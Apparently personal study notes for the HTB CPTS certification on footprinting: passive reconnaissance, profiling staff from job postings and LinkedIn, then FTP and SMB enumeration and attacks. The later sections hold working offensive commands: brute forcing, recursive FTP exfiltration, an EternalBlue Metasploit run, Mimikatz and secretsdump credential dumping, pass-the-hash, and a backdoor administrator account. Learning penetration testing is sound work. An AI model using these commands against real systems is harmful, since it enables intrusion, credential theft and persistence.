---
titulo: "Footprinting: the art of mapping the attack surface"
tipo: apuntes
certificacion: CPTS
area: Infrastructure
fase: Enumeration
fecha: 2026-03-24
tags: [Enumeration, Footprinting]
---

I have just finished the **Footprinting** module from HackTheBox Academy as part of my preparation for the CPTS (Certified Penetration Tester Specialist), and it has taught me how important it is to put real emphasis on enumeration within the methodology.

Here I document my personal methodology and the enumeration vectors I have been collecting for the most common services.

---

### The footprinting mindset

First of all, we need to understand what footprinting is, so I will try to give as precise a definition as possible. Bear in mind, though, that the definition may vary depending on who you ask, since the line between footprinting, reconnaissance and enumeration is often a bit blurry.

Footprinting is the first phase of a pentest. It ranges from passive reconnaissance, that is, publicly available information that doesn't require interacting with the system, to active reconnaissance and the enumeration that follows. The main goal of this process is to gather as much information as possible and then use it to try to gain access.

To do so, we need to answer three key questions:

1. **Which services are exposed?**
2. **Which exact versions are running?**
3. **Do those services have weak or bad configurations?**

This enumeration process can also be divided into three levels of precision:

1. **Infrastructure-based enumeration**
2. **Host-based enumeration**
3. **OS-based enumeration**

And, looking more closely, the following layers can be distinguished:

| Layer | Description | Information categories |
| :--- | :--- | :--- |
| **1. Internet presence** | Identifying the externally accessible infrastructure. | Domains, Subdomains, vHosts, ASN, Netblocks, IPs, Cloud, Security. |
| **2. Gateway** | Identifying perimeter and internal security measures. | Firewalls, DMZ, IPS/IDS, EDR, Proxies, NAC, Segmentation, VPN, Cloudflare. |
| **3. Accessible services** | Interfaces and services hosted externally or internally. | Service type, Functionality, Configuration, Port, Version, Interface. |
| **4. Processes** | Internal processes, sources and destinations associated with the services. | PID, Processed data, Tasks, Source, Destination. |
| **5. Privileges** | Internal permissions and privileges over the accessible services. | Groups, Users, Permissions, Restrictions, Environment. |
| **6. OS setup** | Identifying internal components and the system setup. | OS type, Patch level, Network configuration, Sensitive files. |


### Infrastructure-based enumeration

#### Domain information

Domain recon isn't just about getting a list of subdomains: it's about understanding how the company works and which technologies it needs to operate. In the passive phase we act as "ghost customers" and map the attack surface without sending a single malicious packet to the company's servers.

##### 1. Certificate Transparency

The first step is to analyze the SSL/TLS certificates. Thanks to the *Certificate Transparency* standard, all certificate authorities keep a public log of the certificates they issue. By querying databases such as `crt.sh`, we can extract subdomains that would otherwise be invisible.

```bash
# Extract unique subdomains from crt.sh in a clean format
curl -s https://crt.sh/\?q\=inlanefreight.com\&output\=json | jq . | grep name | cut -d":" -f2 | grep -v "CN=" | cut -d'"' -f2 | awk '{gsub(/\\n/,"\n");}1;' | sort -u
```

##### 2. Resolution and filtering (Shodan)

Once we have the list of subdomains, we need to resolve them to IP addresses.

We have to identify which IPs actually belong to the company and which belong to third-party providers (AWS, Cloudflare), since the latter are usually outside the legal scope of the pentest. The IPs owned by the company can be run through Shodan to passively identify open ports (SSH, web panels, IoT devices) without launching an active Nmap scan.

##### 3. Analyzing DNS records

A simple full DNS query reveals the backbone of the company's technology infrastructure.

```bash
# Extract all available DNS records
dig any domain.com
```

When analyzing the response, each record tells a different story:

 - A records: they give us the hosts' direct IP addresses.
 
 - NS records: they reveal the name servers, which often exposes the main hosting provider.
 
 - MX records: they show who handles the email. If we see aspmx.l.google.com, we know they use Google Workspace (possibly exposed Google Drives). If we see Outlook, they probably use Office 365, Azure AD and SharePoint.

 TXT records are used to verify domain ownership for third-party tools and to configure email security (SPF, DMARC, DKIM). Analyzing these plain-text strings lets us reverse engineer their internal tech stack:

 - Atlassian (atlassian-domain-verification): it gives away that they use tools such as Jira, Confluence or Bitbucket for development.

 - LogMeIn (logmein-verification-code): they have a centralized remote access management system (an extremely valuable target if we manage to compromise credentials).

 - Mailgun / Sendgrid: the company uses email delivery services, which means there are APIs and web interfaces (potential SSRF or IDOR vectors).

 - SPF (v=spf1): the Sender Policy Framework rule is vital, since administrators often directly include internal IP addresses or trusted network ranges that are allowed to send email.

#### Cloud resources

Nowadays it is rare to find an infrastructure that doesn't depend on the cloud (AWS, Azure or GCP) to some extent. However, the fact that Amazon's or Microsoft's underlying infrastructure is secure doesn't mean the company's configuration is.

One of the most common and devastating initial entry vectors is misconfigured cloud storage (S3 buckets on AWS, blobs on Azure or Cloud Storage on GCP) that allows unauthenticated read access. In the passive recon phase, our goal is to find it before touching the main server.

##### 1. Traces in DNS and source code

Administrators often map their storage buckets in their own DNS records for convenience. If, while resolving subdomains, you see something pointing to `s3-website-us-west-2.amazonaws.com`, you already have a thread to pull.

There is also no need to launch aggressive scanners to find these links. A simple look at the source code (HTML/JS) of the main website often reveals buckets used to host static *assets*:

```html
<img src="https://company-assets.s3.amazonaws.com/logo.png" />
<script src="https://storage.googleapis.com/company-prod-js/app.js"></script>
```

##### 2. Google dorking for the cloud

Google constantly indexes the contents of public buckets. With Google dorks we can filter the results to find confidential documents exposed by the target company.

```Plaintext
# Search for indexed S3 buckets containing the company's name
site:s3.amazonaws.com intext:"TargetCompany"

# Search for Azure blobs with PDF or text files
site:blob.core.windows.net inurl:"TargetCompany" ext:pdf | ext:txt
```

##### 3. Specialized OSINT tools

So as not to depend on Google alone, there are third-party services that scan and catalog this cloud infrastructure at scale.

 - Domain.Glass: excellent for an overview of the external infrastructure. It not only reveals subdomains, but often identifies the perimeter security measures (layer 2 of the recon), such as whether the website is protected by Cloudflare's WAF.
 
 - GrayHatWarfare: the go-to search engine for public buckets. It lets you search by keyword (such as the company's name or its internal abbreviations) and filter directly by critical file extensions (.pem, .sql, .env).


#### Staff

We often think passive recon is limited to scanning subdomains and looking for IPs, but the richest source of information about a company's internal infrastructure isn't its servers: it's its employees.

By analyzing professional social networks (such as LinkedIn or Xing) and job boards, we can reverse engineer the technology they use, the programming languages they develop in and even the security measures they have in place.

##### 1. Job postings

When a company publishes a job posting, it is basically publishing a detailed manual of its internal infrastructure.

If we read between the lines of a posting's technical requirements (for a backend position, for example), we can draw immediate tactical conclusions:

* **"Experience with Flask, Django or ASP.NET":** it narrows down the web attack vectors enormously. If they use Django, we will look for Python-specific vulnerabilities and common misconfigurations (such as those described in the OWASP Top 10 for Django).
* **"Use of PostgreSQL and Oracle":** we already know which ports and services to target if we gain internal access or find an SQL injection.
* **"Familiarity with the Atlassian suite (Confluence, Jira, Bitbucket)":** it tells us the company has internal documentation portals. These platforms often suffer from critical vulnerabilities (Confluence RCEs are a classic) or have lax permission settings.

##### 2. Employee profiling

Companies hire talent to apply their skills to the business. An employee's public profile is therefore a direct reflection of the company's internal technology.

Using LinkedIn's advanced filters (by role, industry, location), we can profile two types of strategic targets:
1. **Developers and engineers:** their posts about certifications, current projects or technical problems they have solved on forums reveal the software architecture.
2. **Security staff (Blue Team):** if the company is hiring or already has employees certified in specific technologies (e.g. Splunk, CrowdStrike, AWS Security), they are telling us exactly which EDR, SIEM or WAF tools we will run into when we attempt the intrusion.

##### 3. Public repositories and leaked secrets

Showing personal projects on GitHub is vital for *networking*, but the line between personal and corporate code sometimes gets dangerously blurred.

It is common for developers to:
* Use the same design patterns and folder structure in their public projects as they do at work.
* Accidentally upload code snippets, automation *scripts* or configuration files (`.env`).
* In the worst case, **leak secrets directly in public source code**. A deep analysis of an employee's repositories can reveal hidden personal email addresses, database credentials or *hardcoded JWT tokens* that open the door to the company's infrastructure without launching a single exploit.

### Host-based enumeration

Once we have enough relevant information about how the infrastructure is laid out, we start the recon and enumeration of the hosts we found. Those hosts will be running different services, and our goal is to get as much information as possible about them, either passively or actively. Here we will focus mainly on active enumeration, which means interacting directly with the system.

#### FTP (File Transfer Protocol)

##### What is it?

File Transfer Protocol is a standard network protocol used to transfer files from one host to another over a TCP-based network. It works on a *client-server* model and lets users upload, download and browse the file system of a remote server.

Being an old protocol, its biggest weakness is that it **transmits information in plain text** (credentials included). It supports both authenticated access (username and password) and anonymous access.

##### Ways to connect

Depending on the environment and the tools available on our attacking machine, we can interact with the server in several ways:

```bash
# 1. Standard FTP client (port 21 is the default, so it's optional)
ftp <target-ip>

# 2. Using lftp (an improved version with support for advanced commands)
lftp <target-ip>

# 3. Via a web browser
ftp://user:password@<target-ip>
```
##### Reconnaissance and enumeration (Recon)

Before launching any attack, we need to understand what we are up against. To do so, we will use a series of techniques that give us valuable information, such as the version.

1. **Identification and banner grabbing**: we can use Netcat to capture the service's "welcome message" (banner). This often reveals the exact software and version it is running.

```bash
# Port scan with Nmap
nmap -p 21 <target-ip>

# Manual banner grabbing with Netcat
nc -nv <target-ip> 21
```

2. **Feature enumeration**: FTP servers have different capabilities. The FEAT command lists which additional features the server supports. We can automate this with Nmap:

```bash
nmap -p 21 --script ftp-features <target-ip>
```

3. **FTP directory fuzzing**: many servers have hidden or default directories containing sensitive information. We can force their discovery using web directory fuzzing tools applied to the FTP protocol:

```bash
gobuster dir -u ftp://<target-ip> -w /usr/share/seclists/Discovery/Web-Content/common.txt
```

##### Attack vectors

1. **Anonymous login**: the most basic but surprisingly common vector. It lets any user in without a specific identity to download public files.
 - Username: anonymous or ftp
 - Password: (anything, or leave it blank)

2. **Default credentials**: if anonymous access is disabled, the next step (much quieter than brute forcing) is to try default or common credentials such as admin:admin, root:root, administrator:password or ftpuser:test.

3. **Brute forcing**: if the above fails, we can run dictionary attacks against the service with specialized tools.

```bash
# Brute force with Hydra (dictionary attack)
hydra -L users.txt -P pass.txt -f ftp://<target-ip>

# Brute force with Nmap scripts
nmap -p 21 --script ftp-brute <target-ip>
```

4. **FTP bounce attack**: this is an advanced technique that exploits the FTP protocol's ability to redirect traffic, masking the attacker's origin. It uses the FTP server's PORT command to route data to a third machine, making the attack appear to come from the FTP server itself.

```bash
# Network scan bounced through Nmap
# Makes the scan look like it comes from <FTP_server>
nmap -b <FTP_server>:<port> <target_network>
```
Finally, it is important to take the version we discovered and research whether it has any known public vulnerabilities.

##### Post-exploitation

Once inside, the goal is to extract valuable information or gain command execution on the underlying server.

**Commands (cheat sheet)**

| Command | Description | Example |
| :--- | :--- | :--- |
| **lcd** | Changes the directory on your LOCAL machine | lcd /home/kali/loot |
| **cd** | Changes the directory on the REMOTE server | cd /var/www/html |
| **ls** | Lists the files on the server | ls -la |
| **get** | Downloads a file from the server | get config.php |
| **mget** | Downloads multiple files | mget *.txt |
| **put** | Uploads a file to the server | put exploit.php |
| **mput** | Uploads multiple files | mput *.php |
| **bin / ascii** | Changes the transfer mode (binary for executables/zip, ASCII for text) | bin |

**Bulk download (quick exfiltration)**
Instead of going file by file, we can use wget to clone the whole FTP directory recursively:

```bash
wget -m ftp://anonymous:anonymous@<target-ip>
```

**Escalation: reverse shell through the web**
If the FTP server shares a directory with the web server (for example, we have write access to /var/www/html) and the server supports PHP, we can upload a payload to get an interactive shell.

#### SMB (Server Message Block)

##### What is it?
SMB, also historically known as CIFS (Common Internet File System), is the quintessential network protocol for sharing files and printers, and for inter-process communication (IPC) on Windows networks.

It mainly works over two ports:
* **Port 139 (NetBIOS):** the old way, which requires NetBIOS resolution over TCP/IP.
* **Port 445 (Direct TCP):** the modern way, where SMB runs directly over TCP without the NetBIOS layer.

##### Reconnaissance and enumeration (Recon)

SMB enumeration is an art in itself. Our goal is to discover shares, users, groups and password policies.

###### 1. Detection and banner grabbing
First we check which SMB version is running and whether it supports signing (SMB signing).

```bash
# Basic scan of the SMB ports
nmap -p 139,445 target.com

# In-depth scan to discover versions and dialects
nmap -p 445 --open -sV target.com
nmap --script smb-protocols -p 445 target.com
```

###### 2. Enumerating shares

Command-line tools are essential here to list which folders are exposed.

```bash
# Using smbclient (list anonymously)
smbclient -L //target.com -U anonymous

# Using smbmap (fast, recursive mapping)
smbmap -H target.com
smbmap -H target.com -u username -p password -r
```

###### 3. Extracting users and groups

`enum4linux` is the Swiss Army knife for squeezing information out of Active Directory and Samba servers.

```bash
# Full extraction (users, groups, policies, shares)
enum4linux -a target.com

# Extract only users
enum4linux -U target.com

# Extract the domain password policy
enum4linux -P target.com
```

##### Initial attack vectors

###### 1. Null sessions

A null session is an unauthenticated connection (blank username and password) that historically allowed extracting a huge amount of information from domain controllers. Although it is usually mitigated on modern systems, it is still a must-try.

```bash
# Null session with rpcclient
rpcclient -U "" target.com

# Null session with smbclient and smbmap
smbclient -L //target.com -N
smbmap -H target.com -u "" -p ""
```

###### 2. Brute forcing

If we have a list of valid users (obtained with enum4linux), we can launch a dictionary attack, always being careful not to lock accounts out (account lockout).

```bash
# Brute force with Hydra
hydra -L users.txt -P passwords.txt smb://target.com

# Brute force with Nmap
nmap -p 445 --script smb-brute --script-args userdb=users.txt,passdb=passwords.txt target.com
```

###### 3. Exploiting critical CVEs

SMB has a legendary history of remote code execution (RCE) vulnerabilities. If you find an unpatched system, it is instant access to NT AUTHORITY\SYSTEM.

- **MS08-067 (Netapi)**: a classic on Windows XP/2003 systems.

- **MS17-010 (EternalBlue)**: the infamous exploit used by WannaCry. It affects Windows 7/Server 2008.

- **CVE-2020-0796 (SMBGhost)**: it affects Windows 10/Server 2019 due to a flaw in SMBv3 compression.

```bash
# Example of exploiting EternalBlue with Metasploit
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS target.com
set LHOST attacker-ip
exploit
```

##### Lateral movement

Once we have compromised a host through SMB or have valid credentials, we move on to post-exploitation to expand our control.

###### 1. Credential harvesting (extracting hashes)

If we have administrator privileges, our first step is to dump the password hashes stored locally (SAM) or in memory (LSASS).

```bash
# Dumping NTDS/SAM hashes remotely with Impacket
secretsdump.py domain/user:password@target.com

# Dumping from memory with Mimikatz (if we have a shell)
mimikatz.exe
privilege::debug
sekurlsa::logonpasswords
```

###### 2. Lateral movement (Pass-the-Hash)

With the NTLM hashes we obtained, we don't even need to crack them. We can pass them directly to jump to other machines on the network.

```bash
# Run commands remotely by injecting the hash (PtH)
pth-winexe -U domain/username%hash //another-host.com cmd

# Lateral movement with WMI
wmic /node:another-host.com /user:username /password:password process call create "cmd.exe"
```

###### 3. Basic persistence

We can use our SMB access or a privileged shell to make sure we can get back into the system.

```bash
# Create a hidden user and add it to the local Administrators
net user backdoor P@ssw0rd123! /add
net localgroup administrators backdoor /add
```

**Commands (cheat sheet)**

| Command | Description | Example |
| :--- | :--- | :--- |
| **smbclient** | Interactive connection to an SMB share | smbclient //server/share -U user |
| **smbget** | Recursive file download over SMB | smbget smb://server/share/file |
| **smbpasswd** | Changes a user's SMB password | smbpasswd -r server -U username |
| **smbstatus** | Shows active SMB connections (server) | smbstatus |
| **smbtree** | Visual tree of the network's shares | smbtree |
| **mount -t cifs** | Mounts an SMB folder on your local Linux | mount -t cifs //server/share /mnt/point |